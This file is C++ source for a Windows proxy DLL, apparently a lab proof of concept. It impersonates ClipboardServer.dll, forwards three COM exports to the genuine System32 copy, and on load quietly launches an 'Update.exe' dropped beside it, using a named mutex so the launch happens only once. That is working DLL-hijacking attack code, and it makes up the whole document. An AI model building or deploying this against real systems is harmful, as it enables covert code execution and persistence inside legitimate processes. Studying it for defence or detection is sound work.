#include <windows.h>
                #include <iostream>

extern "C" FARPROC proxy_fns[3];

FARPROC proxy_fns[3] = { 0 };

static HMODULE realDll = NULL;

// Named mutex: first opener keeps the handle open forever (intentional leak).
// While any process still holds it, later loads see ERROR_ALREADY_EXISTS and skip.
static const char kPayloadMutexName[] = "Local\\AutoCOM_ProxyPayload_Once";

// ------------------------------------------------------------
// Helper: build the full path to the dropped EXE (same folder as this DLL)
// ------------------------------------------------------------
static std::wstring GetPayloadExePath(HMODULE hModule, const wchar_t* exeName)
{
    WCHAR dllPath[MAX_PATH] = {0};
    if (GetModuleFileNameW(hModule, dllPath, MAX_PATH) == 0)
        return L"";

    std::wstring fullPath(dllPath);
    size_t pos = fullPath.find_last_of(L"\\");
    if (pos != std::wstring::npos)
        fullPath.erase(pos + 1);      // keep the trailing backslash
    else
        return L"";

    fullPath += exeName;
    return fullPath;
}

DWORD WINAPI LabThread(LPVOID lpParam)
{
    HMODULE hModule = (HMODULE)lpParam;
    // Initialize startup and process information structures
    STARTUPINFOW si = { sizeof(si) };
    PROCESS_INFORMATION pi;

    std::wstring appName = GetPayloadExePath(hModule, L"Update.exe");
    if (appName.empty())
        return 1;

    // Attempt to create the process
    bool success = CreateProcessW(
        appName.c_str(),      // Application name
        NULL,         // Command line arguments
        NULL,         // Process handle not inheritable
        NULL,         // Thread handle not inheritable
        FALSE,        // Set handle inheritance to FALSE
        0,            // No creation flags
        NULL,         // Use parent's environment block
        NULL,         // Use parent's starting directory 
        &si,          // Pointer to STARTUPINFO
        &pi           // Pointer to PROCESS_INFORMATION
    );

    if (success) {        
        // IMPORTANT: Close the handles if you don't need to track the process.
        // Failing to do this causes a resource leak in your application.
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    } else {
        std::cerr << "Failed to launch calculator. Error: " << GetLastError() << std::endl;
    }
    return 0;
}

static void TryRunPayloadOnce(HMODULE hModule)
{
    HANDLE hMutex = CreateMutexA(NULL, FALSE, kPayloadMutexName);
    if (!hMutex)
    {
        return;
    }

    if (GetLastError() == ERROR_ALREADY_EXISTS)
    {
        CloseHandle(hMutex);
        return;
    }

    // Do not CloseHandle(hMutex): keep the mutex alive for this process lifetime.
    CreateThread(NULL, 0, LabThread, hModule, 0, NULL);
}

BOOL APIENTRY DllMain(HMODULE hModule, DWORD reason, LPVOID reserved)
{
    if (reason == DLL_PROCESS_ATTACH)
    {
        DisableThreadLibraryCalls(hModule);

        realDll = LoadLibraryA("C:\\Windows\\System32\\ClipboardServer.dll");

        if (!realDll)
        {
            return FALSE;
        }

        proxy_fns[0] = GetProcAddress(realDll, "DllCanUnloadNow");
        proxy_fns[1] = GetProcAddress(realDll, "DllGetActivationFactory");
        proxy_fns[2] = GetProcAddress(realDll, "DllGetClassObject");

        TryRunPayloadOnce(hModule);
    }

    if (reason == DLL_PROCESS_DETACH)
    {
        if (realDll)
        {
            FreeLibrary(realDll);
        }
    }

    return TRUE;
}
